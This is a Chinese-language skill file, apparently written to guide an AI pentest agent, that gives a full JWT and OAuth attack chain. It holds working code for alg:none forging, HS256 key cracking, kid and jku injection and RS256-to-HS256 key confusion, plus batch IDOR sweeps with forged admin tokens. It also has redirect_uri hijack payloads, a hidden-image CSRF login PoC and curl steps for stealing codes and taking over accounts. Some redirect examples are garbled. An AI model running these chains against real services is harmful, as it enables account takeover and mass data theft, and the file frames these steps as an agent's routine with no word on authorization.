---
name: jwt-oauth-attack-fullchain
description: "JWT+OAuth攻击全链 v1.0 — JWT: alg:none/密钥爆破(HS256)/kid注入/jku头/公钥混淆→API全量数据IDOR批量→OAuth: redirect_uri劫持/state缺失/code复用/CSRF登录/scope升级→账户接管完整链→JWT+OAuth组合攻击"
metadata: 
  node_type: memory
  related: 
    - - - pentest-complete-master
    - - - vulnerability-chaining-master
    - - - cross-skill-chain-trigger
    - - - cors-jwt-oauth-enhanced
    - - - oauth-sso-attack-skill
  type: project
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# JWT+OAuth 攻击全链 v1.0 — Token伪造到账户接管

## Why (为什么需要这个Skill)

现有技能(oauth-sso-attack-skill/jwt-oauth-token-attacks/cors-jwt-oauth-enhanced)存在三个薄弱点：
1. **JWT→API数据全量dump管线缺失**：拿到JWT后只做解析不做全API批量IDOR测试
2. **JWT+OAuth组合攻击链断层**：OAuth code窃取→换JWT→JWT伪造→API越权 缺少完整编排
3. **公钥混淆攻击缺少自动化**：RS256→HS256公钥混淆需要标准化判定+payload生成流程

本Skill补全：
- JWT 6类攻击技法(alg:none/爆破/kid/jku/公钥混淆/过期绕过)
- JWT→全API批量IDOR管线
- OAuth 6类攻击(redirect_uri/state/code/CSRF/scope/隐式授权)
- OAuth→账户接管完整链
- JWT+OAuth组合攻击(窃code→伪造JWT→API越权三连环)

---

## How to apply (如何应用)

### 阶段1: JWT Attack — 6类核心攻击 (60秒)

#### [1.1] JWT自动发现与解析

```bash
# 发现JWT (Headers/Cookies/Body/Storage)
# Cookie: access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
# Authorization: [REDACTED-TOKEN]
# localStorage/sessionStorage 中的 token/jwt/access_token

# 自动解析JWT Header + Payload
# python jwt_tool.py eyJhbGciOi...
```

```python
# jwt_parser.py — JWT自动解析器
import base64, json

def parse_jwt(token):
    """解析JWT三部分"""
    parts = token.split('.')
    if len(parts) != 3:
        return {"error": "not JWT format"}
    def b64decode(s):
        padding = 4 - len(s) % 4
        if padding != 4:
            s += '=' * padding
        return base64.urlsafe_b64decode(s)
    header = json.loads(b64decode(parts[0]))
    payload = json.loads(b64decode(parts[1]))
    return {"header": header, "payload": payload, "signature": parts[2]}
```

#### [1.2] alg:none攻击 (最基础但最致命)

```python
# 原理: 服务端未校验签名 → 改alg为none即绕过
# 修改JWT:
# Header: {"alg":"none","typ":"JWT"}
# Payload: {"sub":"admin","role":"admin","iat":任意时间}
# 签名部分: 空字符串

def jwt_none_attack(payload_dict):
    """生成alg:none的JWT"""
    header = base64url({"alg":"none","typ":"JWT"})
    payload = base64url(payload_dict)
    return f"{header}.{payload}."

# 测试payload:
# {"sub":"admin","role":"admin","iat":1718000000,"exp":9999999999}
# {"user_id":1,"username":"admin","is_superuser":true}
```

#### [1.3] HS256密钥爆破 (弱密钥)

```bash
# 工具: jwt_tool / hashcat / john
# jwt_tool.py:
python jwt_tool.py eyJhbGciOiJIUzI1NiIs... -C -d /usr/share/wordlists/rockyou.txt

# hashcat模式16500:
hashcat -m 16500 jwt.txt /path/to/wordlist.txt

# 密码字典策略:
# - 目标域名/公司名/产品名 → wujing_passgen生成定制字典
# - 常见密钥: secret/secret123/jwt_secret/change_me/thisisasecretkey/123456
# - Base64编码常见密钥
# - MD5/哈希结果作为密钥(常见框架默认行为)
```

#### [1.4] kid注入攻击 (Header注入)

```python
# kid(Key ID)常从请求参数/文件路径/数据库读取 → 注入点

# 场景A: kid路径遍历 → 用已知文件内容当密钥
# Header: {"alg":"HS256","kid":"/dev/null"}  → 空密码签名
# Header: {"alg":"HS256","kid":"/proc/sys/kernel/random/entropy_avail"} → 已知值
# Header: {"alg":"HS256","kid":"public.key"}  → 用public key当HMAC密钥

# 场景B: kid SQL注入 → 控制返回值
# Header: {"alg":"HS256","kid":"' UNION SELECT 'anyvalue' -- "}

# 场景C: kid OS注入 → 读取任意文件
# 有些JWT库把kid直接传给文件系统

def jwt_kid_attack(original_token, target_file="/dev/null"):
    """kid路径遍历攻击"""
    payload = {"alg":"HS256","kid":target_file,"typ":"JWT"}
    header = base64url(payload)
    # 用空签名 (需要知道目标文件内容)
    return f"{header}.{base64url({'sub':'admin'})}.signature_here"
```

#### [1.5] jku头攻击 (JWK Set注入)

```python
# jku(JWK Set URL) → 服务端从攻击者控制的URL获取公钥

# Step1: 攻击者服务器上放恶意jwks.json
# jwks.json:
{
  "keys": [{
    "kty": "RSA",
    "use": "sig",
    "kid": "attacker-key",
    "n": "YOUR_RSA_MODULUS_BASE64URL",
    "e": "AQAB"
  }]
}

# Step2: 用私钥签名JWT, Header指向恶意JWKS
# Header: {"alg":"RS256","jku":"https://example.com/jwks.json","kid":"attacker-key","typ":"JWT"}
# Payload: {"sub":"admin","role":"admin"}
# 签名: 用攻击者的RSA私钥签名

# Step3: 服务端从attacker.com拉公钥验证 → 通过
```

#### [1.6] 公钥混淆攻击 (RS256→HS256关键)

```python
# 原理: 服务端用RS256(非对称)时, 拿到RSA公钥 → 改成HS256(对称)用公钥签名
# 前提: 应用验签时没有严格校验alg字段

# Step1: 获取RSA公钥
# 来源: /jwks.json, /.well-known/jwks, /api/jwks, /public.key, /.env
# 或从已知JWT的jku/jwk头获取

# Step2: 公钥混淆
def jwt_public_key_confusion(public_key_pem, payload_dict):
    """RS256→HS256公钥混淆攻击"""
    # 用RSA公钥当HMAC密钥, 改alg为HS256
    header = base64url({"alg":"HS256","typ":"JWT"})
    payload = base64url(payload_dict)
    message = f"{header}.{payload}"
    # 关键: 用公钥PEM内容作为HMAC-SHA256的密钥
    import hmac, hashlib
    sig = hmac.new(public_key_pem.encode(), message.encode(), hashlib.sha256).digest()
    sig_b64 = base64url(sig)
    return f"{message}.{sig_b64}"

# Step3: 测试
# new_headers = {"alg":"none","typ":"JWT"}  # 先试none
# new_headers = {"alg":"HS256","typ":"JWT"} # 公钥混淆
# new_headers = {"alg":"HS256","kid":"/dev/null"} # kid遍历
```

---

### 阶段2: JWT→API全量数据IDOR批量 (45秒)

```python
# [2.1] 全API端点批量测试 (JWT切换后对比)
# 发现有效JWT后 → 不是只测1个API → 所有API端点都测一遍

import requests, json

def jwt_idor_sweep(base_url, jwt_token, api_endpoints):
    """用JWT访问所有API端点 → 批量IDOR检测"""
    headers = {"Authorization": f"Bearer {jwt_token}"}
    results = []
    for endpoint in api_endpoints:
        # 测试其他用户的资源 → 改用户ID/租户ID
        variations = [
            endpoint.replace("/me/", "/user/2/"),
            endpoint.replace("/my/", "/admin/"),
            endpoint + "?userId=2",
            endpoint + "?tenantId=other",
        ]
        for var_url in variations:
            resp = requests.get(f"{base_url}{var_url}", headers=headers)
            if resp.status_code == 200 and len(resp.text) > 10:
                results.append({"url": var_url, "status": 200, "accessible": True})
    return results

# [2.2] JWT篡改后IDOR自动批量
def jwt_tamper_idor(base_url, original_jwt, api_endpoints):
    """JWT篡改(改sub/role/user_id)后批量IDOR"""
    # 解析原始JWT payload
    payload = parse_jwt(original_jwt)["payload"]
    tamper_templates = [
        {**payload, "sub": "admin", "role": "admin"},
        {**payload, "role": "admin", "is_admin": True},
        {**payload, "user_id": 1},
        {**payload, "sub": "administrator"},
    ]
    for tamper in tamper_templates:
        fake_jwt = jwt_none_attack(tamper)  # 先用none攻击
        jwt_idor_sweep(base_url, fake_jwt, api_endpoints)
```

---

### 阶段3: OAuth Attack — 6类核心攻击 (60秒)

#### [3.1] redirect_uri劫持

```bash
# 原理: OAuth回调URL验证不严格 → 攻击者控制redirect_uri → 窃取authorization code

# 测试手法:
# 原始: https://example.com/oauth/callback
# 绕过:
https://example.com/oauth/[REDACTED-EMAIL]
https://example.com
https://example.com/oauth/callback?redirect=https://example.com
https://example.com/oauth/callback#@example.com
https://example.com/oauth/callback/../example.com
https://example.com/https://example.com/oauth/callback
https://example.com/oauth/callback%0d%example.com  (CRLF注入)
https://example.com/oauth/callback?code=xxx&state=yyy  (双参数)

# CVE-2024-52289: RegEx中.没有转义 → app.comXevil.com绕过
# 正则: ^https://app\\.com/oauth/callback → 但缺$结尾
# 绕过: https://example.com/oauth/callback

# 验证:
# 1. 改redirect_uri为evil.com → 报错?依然跳转?正常流程?
# 2. 改redirect_uri为app.example.com → 跳转?
# 3. 改redirect_uri为空 → 报错泄露默认值?
```

#### [3.2] state参数缺失/可预测 → CSRF登录

```bash
# 原理: OAuth回调中state参数缺失或固定 → 攻击者构造恶意链接 → 用户点击 → 攻击者账号绑定到用户身份
# 场景: 第三方登录(微信/GitHub/Google)绑定现有账号

# 测试:
# 1. 去掉state参数 → OAuth流程是否正常完成?
# 2. state=固定值(如123456) → 是否接受?
# 3. state不校验 → 攻击者可以:
#    a. 自己的OAuth登录 → 拿到auth code
#    b. 构造链接: https://example.com/oauth/callback?code=ATTACKER_CODE&state=XXX
#    c. 诱导受害者点击 → 受害者账号绑定了攻击者的OAuth
#    d. 攻击者用自己OAuth登录 → 进入受害者账号

# CSRF登录PoC:
<img src="https://example.com/oauth/callback?code=ATTACKER_CODE&state=123456" style="display:none">
```

#### [3.3] authorization code复用/窃取

```bash
# 原理: code一次使用后未标记失效或同code多处使用

# 测试:
# 1. 完成一次OAuth正常登录 → 捕获code
# 2. 再用同一个code请求token → 成功?(code复用漏洞)
# 3. 用code A + 不同client_id/redirect_uri请求token → 成功?(code投毒)

# 利用:
# 窃取code方式:
# - redirect_uri劫持 → code发送到evil.com
# - Referer头泄露 → code在URL中 → 其他页面Referer
# - 浏览器历史记录 → code在URL中
# - HTTPS→HTTP降级 → 中间人窃取code
# - OAuth回调页面存在XSS → document.location.href窃取
```

#### [3.4] scope升级 (权限提升)

```bash
# 原理: OAuth授权时scope由前端参数控制 → 篡改scope获取更高权限

# 测试:
# 原始: scope=read_user
# 篡改: scope=read_user write_user admin
# 篡改: scope=read_user,write_user,admin
# 篡改: scope=*
# 篡改: scope=openid profile email admin
# 篡改: scope=read_user%20admin
# 篡改: scope[]=read_user&scope[]=admin

# 关键: 检查token换回后是否有更高的访问权限
```

#### [3.5] 隐式授权模式(Implicit Grant)攻击

```bash
# 原理: OAuth2.0 Implicit Grant → access_token在URL片段#中 → 泄露风险极高
# 2025年后OAuth安全建议已弃用此模式, 但存量系统仍有

# 泄漏场景:
# 1. Referer头 → 页面跳转时URL片段丢失但部分实现仍泄漏
# 2. HTTPS→HTTP资源 → 混合内容页面JS能读取URL
# 3. Service Worker → 可拦截所有请求
# 4. 浏览器扩展 → 全站读取
# 5. 第三方脚本(Analytics/监控) → window.location.hash读取
```

#### [3.6] Token端点攻击

```bash
# Token端点: POST /oauth/token /oauth2/token /token

# Client凭证泄露:
# 检查请求体中的 client_id + client_secret → 可伪造token请求
# client_id固定 → 枚举client_secret?
# client_secret_basic → Base64(client_id:client_secret) → 解码即泄露

# Token端点绕过:
# Authorization头 vs POST body → 不一致通过?
# redirect_uri验证 → 同code不同redirect_uri换token?
# grant_type篡改 → authorization_code→client_credentials→implicit→refresh_token全部支持?

# Refresh Token攻击:
# Refresh token永不过期?
# 一个refresh token可换多个access token?
# 多个设备共享refresh token?
```

---

### 阶段4: OAuth→账户接管完整链 (45秒)

```bash
# [4.1] OAuth账户接管六步链

# Step1: 发现OAuth登录入口
# 页面含: 微信登录 / GitHub登录 / Google登录 / SSO / 第三方登录
window.location.href = "https://example.com/oauth/authorize?client_id=xxx&redirect_uri=..."

# Step2: redirect_uri绕过测试
# 改redirect_uri到攻击者域名 → 看是否跳转
curl -v "https://example.com/oauth/authorize?client_id=xxx&redirect_uri=https://example.com/oauth/callback"

# Step3: state参数测试
# 去掉state → 仍能完成OAuth?
# state=固定值 → 仍能完成?

# Step4: code捕获 (通过redirect_uri劫持)
# 在evil.com收到: GET /oauth/callback?code=AUTH_CODE&state=XXX

# Step5: code→token (验证code复用)
curl -X POST "https://example.com/oauth/token" \
  -d "grant_type=authorization_code&code=AUTH_CODE&redirect_uri=https://example.com/oauth/callback&client_id=xxx&client_secret=yyy"

# Step6: 用token登录 → 进入受害者账户
curl -H "Authorization: Bearer ACCESS_TOKEN" "https://example.com/api/user/profile"
```

---

### 阶段5: JWT+OAuth组合攻击链 (★★★★★ 核心)

```bash
# [5.1] OAuth窃code → JWT伪造 → API越权 (三连环)

# 连环1: OAuth redirect_uri劫持 → 窃取authorization code
# 连环2: code→token端点 → 拿到access_token(JWT格式)
# 连环3: 解析JWT发现alg=none可用 → 或HS256密钥可爆破
# 连环4: 用JWT伪造admin身份 → 全API批量IDOR
# 连环5: 发现API含其他用户数据 → 批量dump

# [5.2] JWT→OAuth Backchannel (JWT作OAuth client_auth)
# 场景: OAuth token端点用JWT作为client_assertion
# 伪造JWT → 换token → 其他client的权限

# [5.3] OAuth→JWT 跨服务提权
# 场景: OAuth2.0 Token是JWT, Token端点返回access_token+id_token
# id_token被另一个服务用于鉴权 (JWT混淆攻击)
# 用OAuth client_credentials拿到base token
# 改alg:none/id_token的sub → 提权admin
# 用提权后的token访问管理API

# [5.4] 全流程Payload模板
def jwt_oauth_combo_attack(base_url, oauth_client_id, oauth_redirect_uri):
    """
    JWT+OAuth组合攻击Payload生成器
    1. OAuth code窃取
    2. JWT伪造
    3. API越权
    """
    # Step1: 构造OAuth劫持链接
    auth_url = f"{base_url}/oauth/authorize?client_id={oauth_client_id}&redirect_uri={oauth_redirect_uri}&response_type=code"
    print(f"[1] OAuth劫持链接: {auth_url}")
    print(f"    诱导受害者点击 → code发送到: {oauth_redirect_uri}")

    # Step2: JWT伪造 (假设拿到access_token是JWT格式)
    fake_admin_jwt = jwt_none_attack({"sub":"admin","role":"admin","iat":1718000000,"exp":9999999999})
    print(f"[2] JWT伪造 (alg:none): {fake_admin_jwt}")

    # Step3: API越权批量
    admin_apis = [
        "/api/admin/users", "/api/admin/roles", "/api/admin/config",
        "/api/admin/logs", "/api/admin/settings", "/api/admin/audit",
    ]
    for api in admin_apis:
        resp = requests.get(f"{base_url}{api}", headers={"Authorization": f"Bearer {fake_admin_jwt}"})
        if resp.status_code == 200:
            print(f"[3] API越权成功: {api} → {len(resp.text)} bytes")

    return {"status": "chain_complete", "jwt": fake_admin_jwt}
```

---

### 阶段6: 自动化检测管线 (45秒)

```bash
# [6.1] JWT自动检测管线
# Step1: 从所有途径提取JWT (Cookie/Header/Storage/流量)
# Step2: 解析Header + Payload → 识别alg/kid/jku
# Step3: alg=none? → 直接绕过 (10秒)
# Step4: alg=HS256? → 爆破弱密钥 → 定制字典+wujing+top100 (30秒)
# Step5: alg=RS256? → 获取公钥(JWKS/well-known)/路径 → 公钥混淆 (20秒)
# Step6: kid=? → 路径遍历测试 (10秒)
# Step7: jku=? → 尝试访问jku URL → 返回自定义JWKS? (10秒)

# [6.2] OAuth自动检测管线
# Step1: 发现OAuth入口 → 提取client_id/redirect_uri/scope
# Step2: redirect_uri绕过 → 10种变形逐个测试
# Step3: state参数检测 → 去掉state/固定state
# Step4: code复用测试 → 同一code多次换token
# Step5: scope升级 → 追加admin/write权限
# Step6: token端点分析 → grant_type枚举
```

---

## 信号表

| 信号 | 触发动作 | 优先级 | 备注 |
|------|---------|--------|------|
| Cookie/Header含`eyJ`开头字符串 | 自动提取JWT→解析Header+Payload | P0 | eyJ=Base64({) JWT必以eyJ开头 |
| JWT Header含`alg:none` | 直接构造none JWT→API批量IDOR | T0 | 10秒出结果 |
| JWT Header含`HS256` | 启动密钥爆破→wujing/wget/字典 | P0 | 先试常见密钥再走字典 |
| JWT Header含`kid`参数 | 测试路径遍历/SQL注入/OS注入 | P0 | kid从外部输入读取即漏洞 |
| JWT Header含`jku`/`jwk`参数 | 访问jku URL→检查是否可外部控制 | P0 | jku指向外部域=高危害 |
| JWT Signature为empty/null | alg:none漏洞确认→API越权 | T0 | 全量API批量IDOR |
| JWT alg=RS256但公钥可获取 | 公钥混淆攻击(RS256→HS256) | P0 | 公钥来源: JWKS/well-known/常见路径 |
| JWT `exp`超时但仍可访问API | JWT过期重用→Token永不过期漏洞 | P1 | 检查refresh token |
| 发现`/oauth/authorize` | OAuth流程检测→redirect_uri测试 | P0 | 提取client_id/scope |
| OAuth redirect_uri可绕过 | redirect_uri劫持→code窃取 | T0 | 10种绕过方法全测 |
| OAuth state参数缺失/固定 | CSRF登录→账户绑定攻击 | P0 | state不校验=账户接管 |
| OAuth code可重复使用2次+ | code复用漏洞→多重身份绑定 | P0 | 同一code换多个token |
| OAuth scope参数前端可控 | scope升级→更高权限token | P1 | scope=admin/scope=* |
| OAuth grant_type可篡改 | token端点返回不同类型token | P1 | authorization_code→client_credentials |
| OAuth client_secret泄露(JS/流量) | 直接换token→所有用户信息 | T0 | secret泄露=全量用户数据 |
| OAuth返回JWT格式access_token | JWT+OAuth组合攻击链 | P0 | 解析→伪造→IDOR |
| OAuth返回带id_token | id_token JWT混淆攻击 | P1 | id_token被另一服务鉴权 |
| Refresh Token永不过期 | 持久化访问→长期数据泄露 | P1 | 检查refresh token有效期 |
| 多个OAuth provider(微信/GitHub/Google) | 跨provider scope提权 | P2 | 同一账号绑定多OAuth |
| OAuth callback页面存在XSS | 窃取code→账户接管 | T0 | code在URL中→XSS窃取 |
| OAuth endpoints HTTP(非HTTPS) | code/token明文捕获→MitM | T0 | HTTPS降级→凭据泄露 |

---

## 工具链

```bash
# JWT攻击
- jwt_tool:           python jwt_tool.py <JWT> -T (所有攻击模式)
- example.com:             在线JWT调试器
- python jwttool.py:  自制JWT解析+伪造器
- hashcat -m 16500:   HS256密钥爆破
- python public_key_confusion.py:  公钥混淆

# OAuth攻击
- Burp OAuth扫描:     自动测试OAuth配置
- curl:               手动OAuth流程测试
- python oauth_poc.html:  CSRF POCOAuth劫持
- interactsh:         OAuth code接收回调

# 组合攻击
- python jwt_oauth_combo.py:  JWT+OAuth组合攻击链
- python jwt_idor_sweep.py:   JWT全API IDOR批量
```
